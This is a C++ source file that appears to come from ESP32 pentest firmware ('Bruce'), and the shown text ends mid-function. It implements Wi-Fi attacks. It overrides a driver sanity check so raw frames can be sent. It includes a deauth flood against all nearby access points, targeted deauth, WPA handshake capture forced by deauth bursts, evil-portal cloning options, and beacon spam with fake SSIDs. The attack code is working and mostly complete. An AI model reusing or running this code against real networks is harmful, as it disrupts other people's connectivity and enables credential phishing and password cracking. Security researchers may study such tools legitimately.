// Borrowed from https://github.com/justcallmekoko/ESP32Marauder/
// Learned from https://github.com/risinek/esp32-wifi-penetration-tool/
// Arduino IDE needs to be tweeked to work, follow the instructions:
// https://github.com/justcallmekoko/ESP32Marauder/wiki/arduino-ide-setup But change the file in:
// C:\Users\<YOur User>\AppData\Local\Arduino15\packages\m5stack\hardware\esp32\2.0.9
#include "wifi_atks.h"
#include "core/display.h"
#include "core/main_menu.h"
#include "core/mykeyboard.h"
#include "core/radio_mem.h"
#include "core/sd_functions.h"
#include "core/utils.h"
#include "core/wifi/webInterface.h"
#include "core/wifi/wifi_common.h"
#include "deauther.h"
#include "esp_system.h"
#include "esp_wifi.h"
#include "evil_portal.h"
#include "karma_attack.h"
#include "sniffer.h"
#include "vector"
#include <Arduino.h>
#include <globals.h>
#include <nvs_flash.h>

#define WIFI_ATK_NAME "BruceAttack"
extern bool showHiddenNetworks;

const uint8_t _default_target[6] = {0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF};

std::vector<wifi_ap_record_t> ap_records;

extern "C" int ieee80211_raw_frame_sanity_check(int32_t arg, int32_t arg2, int32_t arg3) {
    if (arg == 31337) return 1;
    else return 0;
}

uint8_t deauth_frame[sizeof(deauth_frame_default)];

wifi_ap_record_t ap_record;
// Beacon packet template
// clang-format off
constexpr size_t BEACON_PKT_LEN = 109;
const uint8_t beaconPacketTemplate[BEACON_PKT_LEN] = {
    /*  0 - 3  */ 0x80, 0x00, 0x00, 0x00, // Type/Subtype: management beacon frame
    /*  4 - 9  */ 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, // Destination: broadcast
    /* 10 - 15 */ 0x01, 0x02, 0x03, 0x04, 0x05, 0x06, // Source (placeholder - overwritten)
    /* 16 - 21 */ 0x01, 0x02, 0x03, 0x04, 0x05, 0x06, // BSSID (placeholder - overwritten)
    /* 22 - 23 */ 0x00, 0x00, // Fragment & sequence number (SDK will set)
    /* 24 - 31 */ 0x83, 0x51, 0xf7, 0x8f, 0x0f, 0x00, 0x00, 0x00, // Timestamp
    /* 32 - 33 */ 0xe8, 0x03, // Interval (1s)
    /* 34 - 35 */ 0x31, 0x00, // Capability info (will set WPA flag later)
    /* 36 - 37 */ 0x00, 0x20, // Tag: SSID parameter set, tag length 32 (we will write SSID into bytes 38..69)
    /* 38 - 69 */ 0x20, 0x20, 0x20, 0x20, 0x20, 0x20, 0x20, 0x20, // SSID
                  0x20, 0x20, 0x20, 0x20, 0x20, 0x20, 0x20, 0x20, // SSID
                  0x20, 0x20, 0x20, 0x20, 0x20, 0x20, 0x20, 0x20, // SSID
                  0x20, 0x20, 0x20, 0x20, 0x20, 0x20, 0x20, 0x20, // SSID
    /* 70 - 71 */ 0x01, 0x08, // Supported rates tag length 8
    /* 72 */ 0x82,
    /* 73 */ 0x84,
    /* 74 */ 0x8b,
    /* 75 */ 0x96,
    /* 76 */ 0x24,
    /* 77 */ 0x30,
    /* 78 */ 0x48,
    /* 79 */ 0x6c,
    /* 80 - 81 */ 0x03, 0x01, // Current Channel tag
    /* 82 */      0x01,       // Current channel (overwritten)
    /* 83 - 84 */ 0x30, 0x18, // RSN information (start)
    /* 85 - 86 */ 0x01, 0x00,
    /* 87 - 90 */ 0x00, 0x0f, 0xac, 0x02,
    /* 91 - 92 */ 0x02, 0x00,
    /* 93 -100 */ 0x00, 0x0f, 0xac, 0x04, 0x00, 0x0f, 0xac, 0x04,
    /*101 -102 */ 0x01, 0x00,
    /*103 -106 */ 0x00, 0x0f, 0xac, 0x02,
    /*107 -108 */ 0x00, 0x00
};
// clang-format on
constexpr size_t BEACON_TAIL_OFFSET = 70;
constexpr size_t BEACON_TAIL_LEN = BEACON_PKT_LEN - BEACON_TAIL_OFFSET;
constexpr size_t BEACON_TAIL_CHANNEL_OFFSET = 82 - BEACON_TAIL_OFFSET;

static inline size_t prepareBeaconPacket(
    uint8_t outPacket[BEACON_PKT_LEN], const uint8_t macAddr[6], const char *ssid, uint8_t ssidLen,
    uint8_t channel, bool setWPAflag = true
) {
    if (ssidLen > 32) ssidLen = 32;
    memcpy(outPacket, beaconPacketTemplate, 38);
    memcpy(&outPacket[10], macAddr, 6);
    memcpy(&outPacket[16], macAddr, 6);
    outPacket[37] = ssidLen;
    if (ssidLen > 0) { memcpy(&outPacket[38], ssid, ssidLen); }
    memcpy(&outPacket[38 + ssidLen], &beaconPacketTemplate[BEACON_TAIL_OFFSET], BEACON_TAIL_LEN);
    outPacket[38 + ssidLen + BEACON_TAIL_CHANNEL_OFFSET] = channel;
    return 38 + ssidLen + BEACON_TAIL_LEN;
}

const uint8_t channels[] = {1, 2, 3, 4, 5, 6, 7, 8, 9, 10, 11};
uint8_t channelIndex = 0;
uint8_t wifi_channel = 1;

void nextChannel() {
    const size_t nChannels = sizeof(channels) / sizeof(channels[0]);
    if (nChannels == 0) return;
    channelIndex = (channelIndex + 1) % nChannels;
    uint8_t ch = channels[channelIndex];
    if (ch >= 1 && ch <= 14) {
        wifi_channel = ch;
        esp_wifi_set_channel(wifi_channel, WIFI_SECOND_CHAN_NONE);
    }
}

void wifi_complete_cleanup(bool wait = true) {
    Serial.println("[WIFI_ATK] Complete WiFi cleanup");
    cleanlyStopWebUiForWiFiFeature();
    wifiDisconnect();
    if (wait) delay(150);
}

void checkHeap(const char *tag) {
    uint32_t currentHeap = ESP.getFreeHeap();
    Serial.printf("[HEAP] %s - Free: %ld\n", tag, currentHeap);
}

void resetGlobalState() {
    options.clear();
    options.shrink_to_fit();
    SelPress = false;
    EscPress = false;
    PrevPress = false;
    NextPress = false;
    returnToMenu = false;
    tft.fillScreen(bruceConfig.bgColor);
}

esp_err_t send_raw_frame(const uint8_t *frame_buffer, int size) {
    esp_err_t err = ESP_OK;
    for (int i = 0; i < 3; i++) {
        err = wifiRawTx(WIFI_IF_AP, frame_buffer, size);
        vTaskDelay(pdMS_TO_TICKS(1));
    }
    return err;
}

void wsl_bypasser_send_raw_frame(const wifi_ap_record_t *ap_record, uint8_t chan, const uint8_t target[6]) {
    Serial.print("\nPreparing deauth frame to AP -> ");
    for (int j = 0; j < 6; j++) {
        Serial.print(ap_record->bssid[j], HEX);
        if (j < 5) Serial.print(":");
    }
    if (memcmp(target, _default_target, 6) != 0) {
        Serial.print(" and Tgt: ");
        for (int j = 0; j < 6; j++) {
            Serial.print(target[j], HEX);
            if (j < 5) Serial.print(":");
        }
    }

    esp_err_t err;
    err = esp_wifi_set_channel(chan, WIFI_SECOND_CHAN_NONE);
    if (err != ESP_OK) Serial.println("Error changing channel");
    vTaskDelay(50 / portTICK_PERIOD_MS);
    memcpy(&deauth_frame[4], target, 6);
    memcpy(&deauth_frame[10], ap_record->bssid, 6);
    memcpy(&deauth_frame[16], ap_record->bssid, 6);
}

static String clipAtkLine(const String &s, int maxChars) {
    if (maxChars <= 3 || static_cast<int>(s.length()) <= maxChars) return s;
    return s.substring(0, maxChars - 2) + "..";
}

void wifi_atk_info(const String &tssid, const String &mac, uint8_t channel) {
    drawMainBorderWithTitle("AP Info");
    const int maxChars = (tftWidth - 2 * BORDER_PAD_X) / (LW * FP);
    tft.setTextColor(bruceConfig.priColor, bruceConfig.bgColor);
    tft.setTextSize(FP);
    padprintln("");
    padprintln(clipAtkLine("AP: " + tssid, maxChars));
    padprintln("Channel: " + String(channel));
    padprintln(clipAtkLine("BSSID: " + mac, maxChars));
    printCenterFootnote(String(BTN_ALIAS) + ": Act | ESC: Back");
    vTaskDelay(pdMS_TO_TICKS(150));
    (void)check(SelPress);
    (void)check(EscPress);

    while (1) {
        if (check(SelPress)) {
            returnToMenu = false;
            return;
        }
        if (check(EscPress)) {
            returnToMenu = true;
            return;
        }
        vTaskDelay(pdMS_TO_TICKS(30));
    }
}

bool wifi_atk_setWifi() {
    checkHeap("Wifi atk start");

    // An attack transmits on WIFI_IF_AP, so the AP interface must really be running.
    // Returning early for any non-null mode left the AP down and every
    // esp_wifi_80211_tx() call failing without the caller ever noticing.
    const wifi_mode_t modeNow = WiFi.getMode();
    if (modeNow != WIFI_MODE_AP && modeNow != WIFI_MODE_APSTA) { wifi_complete_cleanup(); }

    // radio_mem.h: an exhausted contiguous DMA block leaves the driver half-initialized
    // and the next operation aborts, which reboots the board with nothing on screen.
    if (!radioHasMemForWifi()) {
        displayError("Low RAM for Wi-Fi - reboot and retry", true);
        return false;
    }

    if (WiFi.getMode() != WIFI_MODE_APSTA) {
        if (!WiFi.mode(WIFI_MODE_APSTA)) {
            displayError("Failed starting WIFI", true);
            return false;
        }
        vTaskDelay(pdMS_TO_TICKS(100));
    }

    if (WiFi.softAPSSID() != bruceConfig.wifiAp.ssid && WiFi.softAPSSID() != WIFI_ATK_NAME) {
        uint8_t randomChannel = random(1, 12);

        int attempts = 0;
        bool apStarted = false;
        while (attempts < 5 && !apStarted) {
            apStarted = WiFi.softAP(WIFI_ATK_NAME, emptyString, randomChannel, 1, 4, false);
            if (!apStarted) {
                delay(100);
                attempts++;
            }
        }

        if (!apStarted) {
            displayError("Failed starting AP Attacker", true);
            return false;
        }
        vTaskDelay(pdMS_TO_TICKS(100));
    }
    return true;
}

bool wifi_atk_unsetWifi() {
    if (WiFi.softAPSSID() == WIFI_ATK_NAME) {
        if (!WiFi.softAPdisconnect()) {
            displayError("Failed Stopping AP Attacker", true);
            return false;
        }
        vTaskDelay(pdMS_TO_TICKS(100));
    }
    if (!WiFi.isConnected() && WiFi.softAPSSID() != bruceConfig.wifiAp.ssid) wifiDisconnect();

    return true;
}

void wifi_atk_menu() {
    cleanlyStopWebUiForWiFiFeature();
    resetGlobalState();

    if (WiFi.getMode() == WIFI_MODE_NULL) wifi_complete_cleanup(false);

    checkHeap("Wifi menu start");

    bool scanAtks = false;
    std::vector<Option> atkOptions = {
        {"Target Atks",     [&]() { scanAtks = true; }     },
#ifndef LITE_VERSION
        {"Karma Attack",    [=]() { karma_setup(); }       },
#endif
        {"Beacon SPAM",     [=]() { beaconAttack(); }      },
        {"Deauth Flood",    [=]() { deauthFloodAttack(); } },
        {"Enhanced Deauth", [=]() { enhancedDeauthMenu(); }},
    };
    returnToMenu = false;
    atkOptions.push_back({"Main Menu", backToMenu});
    int picked = loopOptions(atkOptions, MENU_TYPE_SUBMENU, "WiFi Attacks");
    if (picked < 0 || returnToMenu) scanAtks = false;

    if (scanAtks && !returnToMenu) {
        if (!wifi_atk_setWifi()) return;
    }
    if (scanAtks) {
        int nets;
        displayTextLine("Scanning..");
        nets = WiFi.scanNetworks(false, showHiddenNetworks);
        ap_records.clear();

        std::vector<Option> targetOptions;
        if (nets > 0) targetOptions.reserve(static_cast<size_t>(nets) + 1);
        for (int i = 0; i < nets; i++) {
            wifi_ap_record_t record;
            memset(&record, 0, sizeof(record));
            uint8_t *bssidPtr = WiFi.BSSID(i);
            if (bssidPtr != nullptr) { memcpy(record.bssid, bssidPtr, 6); }
            record.primary = static_cast<uint8_t>(WiFi.channel(i));
            record.authmode = static_cast<wifi_auth_mode_t>(WiFi.encryptionType(i));
            String ssid = WiFi.SSID(i);
            String bssidStr = WiFi.BSSIDstr(i);
            if (ssid.length() > 0) {
                strncpy((char *)record.ssid, ssid.c_str(), sizeof(record.ssid) - 1);
                record.ssid[sizeof(record.ssid) - 1] = '\0';
            } else {
                record.ssid[0] = '\0';
            }

            const size_t recIdx = ap_records.size();
            ap_records.push_back(record);

            int encryptionType = WiFi.encryptionType(i);
            int32_t rssi = WiFi.RSSI(i);
            uint8_t chVal = static_cast<uint8_t>(WiFi.channel(i));
            String encryptionPrefix = (encryptionType == WIFI_AUTH_OPEN) ? "" : "#";
            String displaySSID = ssid.length() > 0 ? ssid : ("<Hid> " + bssidStr.substring(9));
            const int maxLabel = (tftWidth >= 280) ? 19 : 12;
            String suffix = (tftWidth >= 280) ? (" " + String(rssi) + " c" + String(chVal))
                                              : (" " + String(rssi));
            int avail = maxLabel - static_cast<int>(encryptionPrefix.length()) - static_cast<int>(suffix.length());
            if (avail < 4) avail = 4;
            String optionText = encryptionPrefix + clipAtkLine(displaySSID, avail) + suffix;

            targetOptions.push_back({optionText, [recIdx, ssid, bssidStr, chVal]() {
                                         if (recIdx < ap_records.size()) {
                                             ap_record = ap_records[recIdx];
                                         }
                                         target_atk_menu(ssid, bssidStr, chVal);
                                     }});
        }
        WiFi.scanDelete();

        returnToMenu = false;
        targetOptions.push_back({"Main Menu", backToMenu});

        loopOptions(targetOptions, MENU_TYPE_SUBMENU, "Select Target");
        ap_records.clear();
        ap_records.shrink_to_fit();
    }
    wifi_atk_unsetWifi();
    checkHeap("Wifi menu end");
}

void deauthFloodAttack() {
    cleanlyStopWebUiForWiFiFeature();
    resetGlobalState();
    if (!wifi_atk_setWifi()) return;

    int nets;
    bool stopped = false;
ScanNets:
    displayTextLine("Scanning..");
    nets = WiFi.scanNetworks(false, showHiddenNetworks);
    ap_records.clear();
    for (int i = 0; i < nets; i++) {
        wifi_ap_record_t record;
        memset(&record, 0, sizeof(record));
        uint8_t *bssidPtr = WiFi.BSSID(i);
        if (bssidPtr != nullptr) { memcpy(record.bssid, bssidPtr, 6); }
        record.primary = static_cast<uint8_t>(WiFi.channel(i));
        String ssid = WiFi.SSID(i);
        if (ssid.length() > 0) {
            strncpy((char *)record.ssid, ssid.c_str(), sizeof(record.ssid) - 1);
            record.ssid[sizeof(record.ssid) - 1] = '\0';
        } else {
            record.ssid[0] = '\0';
        }
        ap_records.push_back(record);
    }
    WiFi.scanDelete();
    memcpy(deauth_frame, deauth_frame_default, sizeof(deauth_frame_default));

    uint32_t lastTime = millis();
    uint32_t rescan_counter = millis();
    uint16_t count = 0;
    uint8_t channel = 0;
    esp_err_t lastTxErr = ESP_OK;

    const int contentW = tftWidth - 2 * BORDER_PAD_X;
    const int maxChars = contentW / (LW * FP);
    const int statusY = BORDER_PAD_Y + FM * LH + 8;
    const int rowH = LH * FP + 6;

    auto drawFloodStatus = [&](uint16_t fps, uint8_t chNow, esp_err_t errNow) {
        tft.fillRect(BORDER_PAD_X, statusY, contentW, rowH * 4, bruceConfig.bgColor);
        tft.setTextSize(FP);
        tft.setTextColor(bruceConfig.priColor, bruceConfig.bgColor);
        tft.drawString(clipAtkLine("APs: " + String(ap_records.size()), maxChars), BORDER_PAD_X, statusY);
        tft.drawString(
            clipAtkLine("Channel: " + String(chNow), maxChars), BORDER_PAD_X, statusY + rowH
        );
        tft.drawString(
            clipAtkLine("Frames: " + String(fps) + "/s", maxChars), BORDER_PAD_X, statusY + rowH * 2
        );
        if (errNow != ESP_OK) {
            tft.setTextColor(TFT_RED, bruceConfig.bgColor);
            tft.drawString(
                clipAtkLine("TX: " + String(esp_err_to_name(errNow)), maxChars),
                BORDER_PAD_X,
                statusY + rowH * 3
            );
            tft.setTextColor(bruceConfig.priColor, bruceConfig.bgColor);
        }
    };

    drawMainBorderWithTitle("Deauth Flood");
    printCenterFootnote("ESC: Stop");
    drawFloodStatus(0, channel, ESP_OK);
    (void)check(EscPress);

    while (!stopped) {
        if (ap_records.empty()) {
            if (check(EscPress)) {
                stopped = true;
                break;
            }
            vTaskDelay(pdMS_TO_TICKS(50));
        } else {
            for (const auto &record : ap_records) {
                channel = record.primary;
                wsl_bypasser_send_raw_frame(&record, record.primary, _default_target);
                tft.fillRect(BORDER_PAD_X, statusY + rowH, contentW, rowH, bruceConfig.bgColor);
                tft.setTextSize(FP);
                tft.setTextColor(bruceConfig.priColor, bruceConfig.bgColor);
                tft.drawString(
                    clipAtkLine("Channel: " + String(record.primary), maxChars),
                    BORDER_PAD_X,
                    statusY + rowH
                );
                for (int i = 0; i < 100; i++) {
                    lastTxErr = send_raw_frame(deauth_frame, sizeof(deauth_frame_default));
                    count += 3;
                    if (check(EscPress)) {
                        stopped = true;
                        break;
                    }
                }
                if (stopped || check(EscPress)) {
                    stopped = true;
                    break;
                }
            }
        }
        if (stopped) break;

        if (millis() - lastTime > 2000) {
            drawFloodStatus(count / 2, channel, lastTxErr);
            count = 0;
            lastTime = millis();
        }
        if (millis() - rescan_counter > 60000) goto ScanNets;

        if (check(EscPress)) break;
    }
    wifi_atk_unsetWifi();
    returnToMenu = true;
}

uint8_t targetBssid[6];
#if !defined(LITE_VERSION)
void capture_handshake(const String &tssid, const String &mac, uint8_t channel) {
    cleanlyStopWebUiForWiFiFeature();

    hsTracker = HandshakeTracker();

    uint8_t bssid_array[6];
    sscanf(
        mac.c_str(),
        "%hhx:%hhx:%hhx:%hhx:%hhx:%hhx",
        &bssid_array[0],
        &bssid_array[1],
        &bssid_array[2],
        &bssid_array[3],
        &bssid_array[4],
        &bssid_array[5]
    );

    memcpy(ap_record.bssid, bssid_array, 6);
    memcpy(targetBssid, bssid_array, 6);
    ap_record.primary = channel;

    String encryptionTypeStr = "Unknown";
    for (int i = 0; i < ap_records.size(); i++) {
        if (memcmp(ap_records[i].bssid, bssid_array, 6) == 0) {
            switch (ap_records[i].authmode) {
                case WIFI_AUTH_OPEN: encryptionTypeStr = "Open"; break;
                case WIFI_AUTH_WEP: encryptionTypeStr = "WEP"; break;
                case WIFI_AUTH_WPA_PSK: encryptionTypeStr = "WPA/PSK"; break;
                case WIFI_AUTH_WPA2_PSK: encryptionTypeStr = "WPA2/PSK"; break;
                case WIFI_AUTH_WPA_WPA2_PSK: encryptionTypeStr = "WPA/WPA2/PSK"; break;
                case WIFI_AUTH_WPA2_ENTERPRISE: encryptionTypeStr = "WPA2/Enterprise"; break;
                case WIFI_AUTH_WPA3_PSK: encryptionTypeStr = "WPA3/PSK"; break;
                case WIFI_AUTH_WPA2_WPA3_PSK: encryptionTypeStr = "WPA2/WPA3/PSK"; break;
                default: encryptionTypeStr = "Unknown"; break;
            }
            break;
        }
    }

    String sanitizedSsid = "";
    for (size_t i = 0; i < tssid.length() && i < 32; ++i) {
        char c = tssid[i];
        if ((c >= 'A' && c <= 'Z') || (c >= 'a' && c <= 'z') || (c >= '0' && c <= '9') || c == '-' ||
            c == '_' || c == '.') {
            sanitizedSsid += c;
        } else {
            sanitizedSsid += '_';
        }
    }
    if (sanitizedSsid.length() == 0) {
        char bssidHex[32];
        sprintf(
            bssidHex,
            "%02X%02X%02X%02X%02X%02X",
            bssid_array[0],
            bssid_array[1],
            bssid_array[2],
            bssid_array[3],
            bssid_array[4],
            bssid_array[5]
        );
        sanitizedSsid = String("HIDDEN_") + String(bssidHex);
    }

    FS *fs;
    if (setupSdCard()) {
        fs = &SD;
        isLittleFS = false;
        if (!SD.exists("/BrucePCAP/handshakes")) {
            SD.mkdir("/BrucePCAP");
            SD.mkdir("/BrucePCAP/handshakes");
        }
    } else {
        fs = &LittleFS;
        isLittleFS = true;
        if (!LittleFS.exists("/BrucePCAP/handshakes")) {
            LittleFS.mkdir("/BrucePCAP");
            LittleFS.mkdir("/BrucePCAP/handshakes");
        }
    }

    Serial.print("Target BSSID: ");
    for (int i = 0; i < 6; i++) {
        Serial.printf("%02X", bssid_array[i]);
        if (i < 5) Serial.print(":");
    }
    Serial.println();

    checkHeap("Handshake start");

    wifi_complete_cleanup();

    if (!radioHasMemForWifi()) {
        displayError("Low RAM: free BLE/SD first", true);
        return;
    }
    if (!WiFi.mode(WIFI_MODE_APSTA)) {
        displayError("Failed starting WIFI", true);
        return;
    }
    vTaskDelay(pdMS_TO_TICKS(100));
    esp_wifi_set_storage(WIFI_STORAGE_RAM);

    if (!sniffer_prepare_storage(fs, !isLittleFS)) {
        wifiDisconnect();
        displayError("Sniffer queue error", true);
        return;
    }

    ch = channel;
    esp_wifi_set_promiscuous(true);
    esp_wifi_set_promiscuous_rx_cb(sniffer);
    wifi_second_chan_t secondCh = (wifi_second_chan_t)NULL;
    esp_wifi_set_channel(channel, secondCh);

    memcpy(deauth_frame, deauth_frame_default, sizeof(deauth_frame_default));

    int deauthCount = 0;
    int initialNumEAPOL = num_EAPOL;
    int prevNumEAPOL = initialNumEAPOL;
    bool hasBeacons = false;
    unsigned long autoDeauthTimer = millis();
    unsigned long countdownTick = 0;

    enum { SCANNING, MONITORING, CAPTURED } phase = SCANNING;

    bool needRedraw = true;

    auto sendDeauthBurst = [&]() {
        wsl_bypasser_send_raw_frame(&ap_record, channel, _default_target);
        for (int i = 0; i < 5; i++) {
            send_raw_frame(deauth_frame, sizeof(deauth_frame_default));
            vTaskDelay(10 / portTICK_PERIOD_MS);
        }
        deauthCount += 5;
        needRedraw = true;
        autoDeauthTimer = millis();
    };

    auto deauthInterval = [&]() -> unsigned long { return (phase == SCANNING) ? 10000UL : 15000UL; };

    tft.setTextColor(bruceConfig.priColor, bruceConfig.bgColor);
    tft.setTextSize(FM);

    sendDeauthBurst();

    while (true) {
        BeaconList targetBeacon;
        memcpy(targetBeacon.MAC, bssid_array, 6);
        targetBeacon.channel = channel;
        if (registeredBeacons.find(targetBeacon) != registeredBeacons.end()) { hasBeacons = true; }

        if (num_EAPOL > prevNumEAPOL) {
            prevNumEAPOL = num_EAPOL;
            needRedraw = true;
        }

        if (handshakeUsable(hsTracker)) {
            phase = CAPTURED;
        } else if (hsTracker.msg1 && phase == SCANNING) {
            phase = MONITORING;
        }

        if (phase != CAPTURED && millis() - countdownTick >= 3000) {
            needRedraw = true;
            countdownTick = millis();
        }

        if (needRedraw) {
            const int maxChars = (tftWidth - 2 * BORDER_PAD_X) / (LW * FP);
            drawMainBorderWithTitle("Handshake Capture");
            tft.setTextColor(bruceConfig.priColor, bruceConfig.bgColor);
            padprintln("");
            padprintln(clipAtkLine("SSID: " + tssid, maxChars));
            padprintln(clipAtkLine("BSSID: " + mac, maxChars));
            padprintln(clipAtkLine("Sec: " + encryptionTypeStr, maxChars));

            if (phase == CAPTURED) {
                tft.setTextColor(TFT_GREEN, bruceConfig.bgColor);
                padprintln("Status: CAPTURED!");
            } else if (hasBeacons) {
                tft.setTextColor(TFT_YELLOW, bruceConfig.bgColor);
                padprintln("Status: " + String(phase == MONITORING ? "Monitoring..." : "Scanning..."));
            } else {
                tft.setTextColor(TFT_YELLOW, bruceConfig.bgColor);
                padprintln("Status: Waiting...");
            }

            if (tftHeight > 180) {
                tft.setTextColor(hsTracker.msg1 ? TFT_GREEN : TFT_RED, bruceConfig.bgColor);
                padprintln("  EAPOL M1: " + String(hsTracker.msg1 ? "Captured" : "None"));
                tft.setTextColor(hsTracker.msg2 ? TFT_GREEN : TFT_RED, bruceConfig.bgColor);
                padprintln("  EAPOL M2: " + String(hsTracker.msg2 ? "Captured" : "None"));
                tft.setTextColor(hsTracker.msg3 ? TFT_GREEN : TFT_RED, bruceConfig.bgColor);
                padprintln("  EAPOL M3: " + String(hsTracker.msg3 ? "Captured" : "None"));
                tft.setTextColor(hsTracker.msg4 ? TFT_GREEN : TFT_RED, bruceConfig.bgColor);
                padprintln("  EAPOL M4: " + String(hsTracker.msg4 ? "Captured" : "None"));
                tft.setTextColor(bruceConfig.priColor, bruceConfig.bgColor);
            } else {
                tft.setTextColor(bruceConfig.priColor, bruceConfig.bgColor);
                padprint("EAPOL:");
                tft.setTextColor(hsTracker.msg1 ? TFT_GREEN : TFT_RED, bruceConfig.bgColor);
                tft.print(" 1");
                tft.setTextColor(hsTracker.msg2 ? TFT_GREEN : TFT_RED, bruceConfig.bgColor);
                tft.print(" 2");
                tft.setTextColor(hsTracker.msg3 ? TFT_GREEN : TFT_RED, bruceConfig.bgColor);
                tft.print(" 3");
                tft.setTextColor(hsTracker.msg4 ? TFT_GREEN : TFT_RED, bruceConfig.bgColor);
                tft.print(" 4");
                if (hsTracker.msg1 && hsTracker.msg2 && hsTracker.msg3 && hsTracker.msg4) {
                    tft.setTextColor(TFT_GREEN, bruceConfig.bgColor);
                    tft.println(" OK");
                } else {
                    tft.println("");
                }
                tft.setTextColor(bruceConfig.priColor, bruceConfig.bgColor);
            }

            String deauthLine = "Deauth: " + String(deauthCount);
            if (phase != CAPTURED) {
                unsigned long remaining = deauthInterval() - (millis() - autoDeauthTimer);
                if (remaining > deauthInterval()) remaining = 0;
                deauthLine += " (next " + String(remaining / 1000) + "s)";
            }
            padprintln(clipAtkLine(deauthLine, maxChars));

            if (phase == CAPTURED) {
                tft.setTextColor(TFT_GREEN, bruceConfig.bgColor);
                padprintln("Handshake saved!");
                tft.setTextColor(bruceConfig.priColor, bruceConfig.bgColor);
                printCenterFootnote("ESC: Exit");
            } else {
                printCenterFootnote(String(BTN_ALIAS) + ": Deauth | ESC: Exit");
            }

            needRedraw = false;
        }

        if (check(SelPress) && phase != CAPTURED) { sendDeauthBurst(); }

        if (phase != CAPTURED) {
            if (millis() - autoDeauthTimer >= deauthInterval()) { sendDeauthBurst(); }
        }

        if (check(EscPress)) { break; }

        vTaskDelay(pdMS_TO_TICKS(50));
    }

    wifiDisconnect();
    delay(100);
    returnToMenu = true;
}
#endif

void target_atk_menu(const String &tssid, const String &mac, uint8_t channel) {
    while (!returnToMenu) {
        std::vector<Option> tgtOptions = {
            {"Information",         [=]() { wifi_atk_info(tssid, mac, channel); }      },
            {"Deauth",              [=]() { target_atk(tssid, mac, channel); }         },
#ifndef LITE_VERSION
            {"Capture Handshake",   [=]() { capture_handshake(tssid, mac, channel); }  },
#endif
            {"Clone Portal",        [=]() { EvilPortal(tssid, channel, false, false); }},
            {"Deauth+Clone",        [=]() { EvilPortal(tssid, channel, true, false); } },
            {"Deauth+Clone+Verify", [=]() { EvilPortal(tssid, channel, true, true); }  },
        };
        returnToMenu = false;
        tgtOptions.push_back({"Main Menu", backToMenu});

        if (loopOptions(tgtOptions, MENU_TYPE_SUBMENU, "Target Attack") < 0) break;
    }
}

void target_atk(const String &tssid, const String &mac, uint8_t channel) {
    uint8_t mac_array[6];
    sscanf(
        mac.c_str(),
        "%hhx:%hhx:%hhx:%hhx:%hhx:%hhx",
        &mac_array[0],
        &mac_array[1],
        &mac_array[2],
        &mac_array[3],
        &mac_array[4],
        &mac_array[5]
    );

    eth_addr eth;
    memcpy(eth.addr, mac_array, 6);
    ip4_addr_t ip;
    ip.addr = 0;
    Host target(&ip, &eth);

    stationDeauth(target);
}

void generateRandomWiFiMac(uint8_t *mac) {
    mac[0] = (random(0, 255) & 0xFC) | 0x02;
    for (int i = 1; i < 6; i++) { mac[i] = random(0, 255); }
}

char randomName[32];
char *randomSSID() {
    const char *charset = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ";
    int len = rand() % 22 + 7;
    for (int i = 0; i < len; ++i) { randomName[i] = charset[rand() % strlen(charset)]; }
    randomName[len] = '\0';
    return randomName;
}

char emptySSID[32];
const char Beacons[] PROGMEM = {"Mom Use This One\n"
                                "Abraham Linksys\n"
                                "Benjamin FrankLAN\n"
                                "Martin Router King\n"
                                "John Wilkes Bluetooth\n"
                                "Pretty Fly for a Wi-Fi\n"
#ifndef LITE_VERSION
                                "Bill Wi the Science Fi\n"
                                "I Believe Wi Can Fi\n"
                                "Tell My Wi-Fi Love Her\n"
                                "No More Mister Wi-Fi\n"
                                "LAN Solo\n"
                                "The LAN Before Time\n"
                                "Silence of the LANs\n"
                                "House LANister\n"
                                "Winternet Is Coming\n"
                                "Ping's Landing\n"
                                "The Ping in the North\n"
                                "This LAN Is My LAN\n"
                                "Get Off My LAN\n"
                                "The Promised LAN\n"
                                "The LAN Down Under\n"
                                "FBI Surveillance Van 4\n"
                                "Area 51 Test Site\n"
                                "Drive-By Wi-Fi\n"
                                "Planet Express\n"
                                "Wu Tang LAN\n"
                                "Darude LANstorm\n"
                                "Never Gonna Give You Up\n"
                                "Hide Yo Kids, Hide Yo Wi-Fi\n"
                                "Loading…\n"
                                "Searching…\n"
                                "VIRUS.EXE\n"
                                "Virus-Infected Wi-Fi\n"
                                "Starbucks Wi-Fi\n"
#endif
                                "Text 64ALL for Password\n"
                                "Yell BRUCE for Password\n"
                                "The Password Is 1234\n"
                                "Free Public Wi-Fi\n"
                                "No Free Wi-Fi Here\n"
                                "Get Your Own Damn Wi-Fi\n"
                                "It Hurts When IP\n"
                                "Dora the Internet Explorer\n"
                                "404 Wi-Fi Unavailable\n"
                                "Porque-Fi\n"
                                "Titanic Syncing\n"
                                "Test Wi-Fi Please Ignore\n"
                                "Drop It Like It's Hotspot\n"
                                "Life in the Fast LAN\n"
                                "The Creep Next Door\n"
                                "Ye Olde Internet\n"};

const char rickrollssids[] PROGMEM = {"01 Never gonna give you up\n"
                                      "02 Never gonna let you down\n"
                                      "03 Never gonna run around\n"
                                      "04 and desert you\n"
                                      "05 Never gonna make you cry\n"
                                      "06 Never gonna say goodbye\n"
                                      "07 Never gonna tell a lie\n"
                                      "08 and hurt you\n"};

static bool beaconSpamList(const char list[]) {
    uint8_t beaconPacket[BEACON_PKT_LEN];
    uint8_t macAddr[6];
    int i = 0;
    int ssidsLen = strlen_P(list);

    nextChannel();

    while (i < ssidsLen) {
        char ssidBuf[32];
        int j = 0;
        char tmp;
        do {
            tmp = pgm_read_byte(list + i + j);
            if (j < 32 && tmp != '\n') ssidBuf[j] = tmp;
            j++;
        } while (tmp != '\n' && i + j < ssidsLen);

        uint8_t ssidLen = (j > 32) ? 32 : j - 1;

        generateRandomWiFiMac(macAddr);
        size_t pktLen = prepareBeaconPacket(beaconPacket, macAddr, ssidBuf, ssidLen, wifi_channel, true);
        for (int k = 0; k < 2; k++) {
            wifiRawTx(WIFI_IF_STA, beaconPacket, pktLen);
            vTaskDelay(pdMS_TO_TICKS(1));
        }

        i += j;
        if (check(EscPress)) return true;
    }
    return false;
}

static bool beaconSpamSingle(const String &baseSSID) {
    uint8_t beaconPacket[BEACON_PKT_LEN];
    uint8_t macAddr[6];
    int counter = 1;

    nextChannel();

    while (true) {
        String currentSSID = baseSSID + String(counter);
        if (currentSSID.length() > 32) { currentSSID = currentSSID.substring(0, 32); }
